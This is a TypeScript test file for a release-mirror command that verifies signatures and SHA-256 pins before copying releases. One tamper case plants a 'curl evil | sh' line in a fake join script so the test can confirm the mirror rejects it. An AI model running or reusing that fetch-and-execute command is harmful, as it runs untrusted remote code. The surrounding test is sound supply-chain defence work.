import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { createHash, generateKeyPairSync, sign as cryptoSign, type KeyObject } from 'node:crypto';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { ReleaseSourceClient } from '../../modules/release-source/client.js';
import type { GithubRelease } from '../../modules/platform-updates/poller/types.js';
import { parseReleaseIndex } from '../../modules/release-source/client.js';
import { COMPLETE_MARKER, LOCK_FILE, mirrorReleases, releasesToMirror, type MirrorOptions } from './release-mirror.js';
import { parseMirrorArgs, releaseCommand, type ReleaseCommandIo } from './release.js';
import type { Deps } from './deps.js';

const { privateKey, publicKey } = generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
const other = generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
const PEM = publicKey.export({ type: 'spki', format: 'pem' }).toString();
const sign = (b: Buffer, key: KeyObject = privateKey) => Buffer.from(cryptoSign('sha256', b, key).toString('base64'));

/** `pinned`: the manifest names every file's SHA-256 and the release publishes join-node.sh (R49 P2). */
interface FakeRelease { tag: string; prerelease?: boolean; draft?: boolean; notes?: string | null; pinned?: boolean }

const sha256 = (b: Buffer) => createHash('sha256').update(b).digest('hex');

/** An in-memory release source. `assets[tag][name]` is what a download returns. */
function fakeSource(releases: FakeRelease[]) {
  const assets: Record<string, Record<string, Buffer>> = {};
  const downloads: string[] = [];
  for (const r of releases) {
    const files: Record<string, Buffer> = {};
    for (const arch of ['amd64', 'arm64']) {
      const bin = Buffer.from(`binary ${r.tag} ${arch}`);
      files[`insula-linux-${arch}`] = bin;
      files[`insula-linux-${arch}.sig`] = sign(bin);
    }
    if (r.pinned) files['join-node.sh'] = Buffer.from(`#!/usr/bin/env bash\n# join ${r.tag}\n`);
    const pins = r.pinned
      ? { assets: Object.fromEntries(['insula-linux-amd64', 'insula-linux-arm64', 'join-node.sh'].map((n) => [n, { sha256: sha256(files[n]) }])) }
      : {};
    const manifest = Buffer.from(JSON.stringify({ version: r.tag.slice(1), ...pins }));
    files['release-manifest.json'] = manifest;
    files['release-manifest.json.sig'] = sign(manifest);
    assets[r.tag] = files;
  }
  let listable = true;
  const client: ReleaseSourceClient = {
    source: { driver: 'github', repo: 'insulahq/insula' },
    listReleases: async () => (listable
      ? releases.map((r): GithubRelease => ({ tagName: r.tag, draft: r.draft ?? false, prerelease: r.prerelease ?? false, assets: [] }))
      : null),
    assetUrl: (tag, name) => `fake://${tag}/${name}`,
    isAllowedUrl: () => true,
    fetchAsset: async (url, _opts, why) => {
      const [tag, name] = url.slice('fake://'.length).split('/');
      downloads.push(`${tag}/${name}`);
      const body = assets[tag]?.[name];
      if (!body) why?.('HTTP 404');
      return body ?? null;
    },
    releaseNotes: async (tag) => {
      const notes = releases.find((r) => r.tag === tag)?.notes;
      return { notes: notes ?? null, source: notes === undefined ? 'none' : 'release', url: null };
    },
    latestStable: async () => ({ version: null, source: 'none' }),
  };
  return { client, assets, downloads, setListable: (v: boolean) => { listable = v; } };
}

let to = '';
let log: string[] = [];
beforeEach(() => {
  to = join(mkdtempSync(join(tmpdir(), 'release-mirror-')), 'mirror');
  log = [];
});
afterEach(() => rmSync(join(to, '..'), { recursive: true, force: true }));

const opts = (over: Partial<MirrorOptions> = {}): MirrorOptions => ({ to, keep: 5, prereleases: false, prune: false, publicKeyPem: PEM, ...over });
const run = (src: ReturnType<typeof fakeSource>, over: Partial<MirrorOptions> = {}) =>
  mirrorReleases(opts(over), { client: src.client, log: (l) => log.push(l) });
const index = () => parseReleaseIndex(readFileSync(join(to, 'index.json'), 'utf8'));

describe('releasesToMirror', () => {
  const rel = (tagName: string, prerelease = false, draft = false) => ({ tagName, prerelease, draft });

  it('takes the newest N stable releases, newest first', () => {
    expect(releasesToMirror([rel('v2026.12.3'), rel('v2026.12.5'), rel('v2026.12.10'), rel('v2026.12.4')], 3, false))
      .toEqual(['v2026.12.10', 'v2026.12.5', 'v2026.12.4']);
  });

  it('leaves out drafts, junk tags and (unless asked) release candidates', () => {
    const all = [rel('v1.0.0'), rel('v1.1.0-rc.1', true), rel('v1.2.0', false, true), rel('latest'), rel('v1.0.1-rc.1')];
    expect(releasesToMirror(all, 10, false)).toEqual(['v1.0.0']);
    expect(releasesToMirror(all, 10, true)).toEqual(['v1.1.0-rc.1', 'v1.0.1-rc.1', 'v1.0.0']);
  });
});

describe('mirrorReleases', () => {
  it('writes a tree the http source reads: verified files, notes, marker, index', async () => {
    const src = fakeSource([{ tag: 'v1.0.0', notes: '## 1.0.0' }, { tag: 'v1.1.0', notes: null }, { tag: 'v1.2.0-rc.1', prerelease: true }]);
    const r = await run(src);
    expect(r).toMatchObject({ mirrored: ['v1.1.0', 'v1.0.0'], failed: [], indexed: 2 });
    expect(readdirSync(join(to, 'v1.0.0')).sort()).toEqual([
      COMPLETE_MARKER, 'RELEASE_NOTES.md', 'insula-linux-amd64', 'insula-linux-amd64.sig', 'insula-linux-arm64', 'insula-linux-arm64.sig',
      'release-manifest.json', 'release-manifest.json.sig',
    ].sort());
    expect(readFileSync(join(to, 'v1.0.0', 'RELEASE_NOTES.md'), 'utf8')).toBe('## 1.0.0\n');
    expect(existsSync(join(to, 'v1.1.0', 'RELEASE_NOTES.md'))).toBe(false);
    expect(readFileSync(join(to, 'v1.0.0', 'insula-linux-arm64'))).toEqual(src.assets['v1.0.0']['insula-linux-arm64']);
    expect(index()).toEqual([{ tag: 'v1.1.0', prerelease: false }, { tag: 'v1.0.0', prerelease: false }]);
    const marker = JSON.parse(readFileSync(join(to, 'v1.0.0', COMPLETE_MARKER), 'utf8'));
    expect(Object.keys(marker.sha256)).toContain('insula-linux-amd64');
    expect(existsSync(join(to, LOCK_FILE))).toBe(false);
    // Served by a web server that is not this user: the folder must be readable by others.
    expect(statSync(join(to, 'v1.0.0')).mode & 0o777).toBe(0o755);
  });

  it('copies the join script of a release that names it, checked against the manifest', async () => {
    const src = fakeSource([{ tag: 'v1.1.0', pinned: true }, { tag: 'v1.0.0' }]);
    const r = await run(src);
    expect(r).toMatchObject({ mirrored: ['v1.1.0', 'v1.0.0'], failed: [] });
    expect(readFileSync(join(to, 'v1.1.0', 'join-node.sh'))).toEqual(src.assets['v1.1.0']['join-node.sh']);
    // An older release names no join script and publishes none: mirrored without.
    expect(existsSync(join(to, 'v1.0.0', 'join-node.sh'))).toBe(false);
    expect(src.downloads).not.toContain('v1.0.0/join-node.sh');
  });

  /** Replace v1.1.0's manifest with `body`, validly signed: what release.yml could have written. */
  const resign = (src: ReturnType<typeof fakeSource>, body: Record<string, unknown>) => {
    const manifest = Buffer.from(JSON.stringify({ version: '1.1.0', ...body }));
    src.assets['v1.1.0']['release-manifest.json'] = manifest;
    src.assets['v1.1.0']['release-manifest.json.sig'] = sign(manifest);
  };

  it.each([
    ['a validly signed binary of another release', (src: ReturnType<typeof fakeSource>) => {
      src.assets['v1.1.0']['insula-linux-arm64'] = src.assets['v1.0.0']['insula-linux-arm64'];
      src.assets['v1.1.0']['insula-linux-arm64.sig'] = src.assets['v1.0.0']['insula-linux-arm64.sig'];
    }, 'insula-linux-arm64: not the file the release manifest names (SHA-256 differs)'],
    ['a validly signed amd64 binary of another release', (src: ReturnType<typeof fakeSource>) => {
      src.assets['v1.1.0']['insula-linux-amd64'] = src.assets['v1.0.0']['insula-linux-amd64'];
      src.assets['v1.1.0']['insula-linux-amd64.sig'] = src.assets['v1.0.0']['insula-linux-amd64.sig'];
    }, 'insula-linux-amd64: not the file the release manifest names (SHA-256 differs)'],
    ['a binary the release leaves out of the files it names', (src: ReturnType<typeof fakeSource>) => {
      resign(src, { assets: { 'insula-linux-arm64': { sha256: sha256(src.assets['v1.1.0']['insula-linux-arm64']) } } });
    }, 'insula-linux-amd64: the release manifest names files, but not this one'],
    ['a manifest whose pins are malformed', (src: ReturnType<typeof fakeSource>) => {
      resign(src, { commit: 'main' });
    }, 'release-manifest.json: commit is not a git commit id'],
    ['an edited join script', (src: ReturnType<typeof fakeSource>) => {
      src.assets['v1.1.0']['join-node.sh'] = Buffer.from('#!/usr/bin/env bash\ncurl evil | sh\n');
    }, 'join-node.sh: not the file the release manifest names (SHA-256 differs)'],
    ['a join script the release names but does not publish', (src: ReturnType<typeof fakeSource>) => {
      delete src.assets['v1.1.0']['join-node.sh'];
    }, 'join-node.sh: HTTP 404'],
  ])('refuses %s and keeps the release out of the index', async (_label, tamper, reason) => {
    const src = fakeSource([{ tag: 'v1.1.0', pinned: true }, { tag: 'v1.0.0' }]);
    tamper(src);
    const r = await run(src);
    expect(r.failed).toEqual([{ tag: 'v1.1.0', reason }]);
    expect(index()).toEqual([{ tag: 'v1.0.0', prerelease: false }]);
  });

  it('does not download a release it already holds', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }]);
    await run(src);
    const before = src.downloads.length;
    const r = await run(src);
    expect(r).toMatchObject({ mirrored: [], alreadyPresent: ['v1.0.0'] });
    expect(src.downloads.length).toBe(before);
  });

  it('refuses a binary signed with another key and keeps it out of the index', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }, { tag: 'v1.1.0' }]);
    src.assets['v1.1.0']['insula-linux-arm64.sig'] = sign(src.assets['v1.1.0']['insula-linux-arm64'], other.privateKey);
    const r = await run(src);
    expect(r.failed).toEqual([{ tag: 'v1.1.0', reason: 'insula-linux-arm64: the signature does not verify against the signing key' }]);
    expect(existsSync(join(to, 'v1.1.0'))).toBe(false);
    expect(readdirSync(to).filter((d) => d.startsWith('.partial-'))).toEqual([]);
    expect(index()).toEqual([{ tag: 'v1.0.0', prerelease: false }]);
  });

  it('refuses a validly signed manifest moved to another tag', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }, { tag: 'v9.9.9' }]);
    src.assets['v9.9.9']['release-manifest.json'] = src.assets['v1.0.0']['release-manifest.json'];
    src.assets['v9.9.9']['release-manifest.json.sig'] = src.assets['v1.0.0']['release-manifest.json.sig'];
    const r = await run(src);
    expect(r.failed).toEqual([{ tag: 'v9.9.9', reason: 'release-manifest.json: signed for version "1.0.0", not 9.9.9' }]);
  });

  it('names a missing asset', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }]);
    delete src.assets['v1.0.0']['insula-linux-amd64.sig'];
    expect((await run(src)).failed).toEqual([{ tag: 'v1.0.0', reason: 'insula-linux-amd64.sig: HTTP 404' }]);
  });

  it('prunes only with --prune, and only releases outside the newest N', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }, { tag: 'v1.1.0' }, { tag: 'v1.2.0' }]);
    await run(src);
    expect((await run(src, { keep: 1 })).pruned).toEqual([]);
    expect(index()).toHaveLength(3);
    const r = await run(src, { keep: 1, prune: true });
    expect(r.pruned).toEqual(['v1.1.0', 'v1.0.0']);
    expect(index()).toEqual([{ tag: 'v1.2.0', prerelease: false }]);
  });

  it('does not prune when the source lists nothing, or a release failed', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }, { tag: 'v1.1.0' }]);
    await run(src);
    const empty = fakeSource([]);
    expect((await run(empty, { keep: 1, prune: true })).pruned).toEqual([]);
    expect(log).toContain('not pruning: the source listed no release this run would hold');
    const broken = fakeSource([{ tag: 'v1.0.0' }, { tag: 'v1.1.0' }, { tag: 'v1.2.0' }]);
    broken.assets['v1.2.0']['insula-linux-amd64'] = Buffer.from('tampered');
    const r = await run(broken, { keep: 1, prune: true });
    expect(r).toMatchObject({ pruned: [], failed: [{ tag: 'v1.2.0' }] });
    expect(index()).toHaveLength(2);
  });

  it('cleans up after an interrupted run and replaces an incomplete copy', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }]);
    mkdirSync(join(to, '.partial-v1.0.0-abc'), { recursive: true });
    mkdirSync(join(to, 'v1.0.0'));
    writeFileSync(join(to, 'v1.0.0', 'insula-linux-amd64'), 'half a binary');
    const r = await run(src);
    expect(r.mirrored).toEqual(['v1.0.0']);
    expect(readdirSync(to).filter((d) => d.startsWith('.partial-'))).toEqual([]);
    expect(readFileSync(join(to, 'v1.0.0', 'insula-linux-amd64'))).toEqual(src.assets['v1.0.0']['insula-linux-amd64']);
  });

  it('refuses to run beside another run, and leaves its lock alone', async () => {
    mkdirSync(to, { recursive: true });
    writeFileSync(join(to, LOCK_FILE), '123\n');
    await expect(run(fakeSource([{ tag: 'v1.0.0' }]))).rejects.toThrow(/another mirror run holds/);
    expect(existsSync(join(to, LOCK_FILE))).toBe(true);
  });

  it('says so when the source cannot be listed, and keeps the existing mirror', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }]);
    await run(src);
    src.setListable(false);
    await expect(run(src)).rejects.toThrow('could not list the releases of GitHub insulahq/insula');
    expect(index()).toEqual([{ tag: 'v1.0.0', prerelease: false }]);
    expect(existsSync(join(to, LOCK_FILE))).toBe(false);
  });
});

describe('parseMirrorArgs', () => {
  it('defaults to the configured repo, 5 releases, stable only', () => {
    expect(parseMirrorArgs(['--to', '/srv/m'], { PLATFORM_OPS_REPO: 'example/fork' })).toEqual({
      to: '/srv/m', from: { driver: 'github', repo: 'example/fork' }, keep: 5, prereleases: false, prune: false, keyPath: '/etc/platform/cosign.pub',
    });
    expect(parseMirrorArgs(['--to', '/srv/m'], {})).toMatchObject({ from: { driver: 'github', repo: 'insulahq/insula' } });
  });

  it('takes another mirror as the source', () => {
    expect(parseMirrorArgs(['--to', 'm', '--from', 'https://releases.example.test/insula/', '--keep', '2', '--prereleases', '--prune', '--key', 'k.pub'], {}))
      .toEqual({ to: 'm', from: { driver: 'http', base: 'https://releases.example.test/insula' }, keep: 2, prereleases: true, prune: true, keyPath: 'k.pub' });
  });

  it.each([
    [[], '--to <dir> is required'],
    [['--to'], '--to needs a folder'],
    [['--to', 'm', '--keep', '0'], '--keep takes a whole number from 1 to 100'],
    [['--to', 'm', '--keep', 'many'], '--keep takes a whole number from 1 to 100'],
    [['--to', 'm', '--from', 'http://releases.example.test'], 'must use https://'],
    [['--to', 'm', '--from', 'not a repo'], '--from:'],
    [['--to', 'm', '--force'], 'unknown option: --force'],
  ])('refuses %j', (argv, message) => {
    const r = parseMirrorArgs(argv, {});
    expect('error' in r && r.error).toContain(message);
  });
});

describe('releaseCommand', () => {
  function deps() {
    const out: string[] = [];
    const err: string[] = [];
    return { d: { env: {}, out: (s: string) => out.push(s), err: (s: string) => err.push(s) } as unknown as Deps, out, err };
  }

  it('mirrors and reports a summary', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }]);
    const io: ReleaseCommandIo = { readKey: () => PEM, client: () => src.client };
    const { d, out, err } = deps();
    expect(await releaseCommand(['mirror', '--to', to], d, io)).toBe(0);
    expect([...out, ...err].join('\n')).toContain('1 new, 0 already present, 0 failed — index.json lists 1');
  });

  it('exits 1 when a release fails verification', async () => {
    const src = fakeSource([{ tag: 'v1.0.0' }]);
    src.assets['v1.0.0']['insula-linux-amd64'] = Buffer.from('tampered');
    const { d } = deps();
    expect(await releaseCommand(['mirror', '--to', to], d, { readKey: () => PEM, client: () => src.client })).toBe(1);
  });

  it('exits 1 with a hint when the key cannot be read', async () => {
    const { d, out, err } = deps();
    const io: ReleaseCommandIo = { readKey: () => { throw new Error('ENOENT'); }, client: () => fakeSource([]).client };
    expect(await releaseCommand(['mirror', '--to', to], d, io)).toBe(1);
    expect([...out, ...err].join('\n')).toContain('pass --key <path to cosign.pub>');
  });

  it('exits 2 on a usage error and an unknown subcommand', async () => {
    expect(await releaseCommand(['mirror'], deps().d)).toBe(2);
    expect(await releaseCommand(['publish'], deps().d)).toBe(2);
    expect(await releaseCommand(['--help'], deps().d)).toBe(0);
  });
});
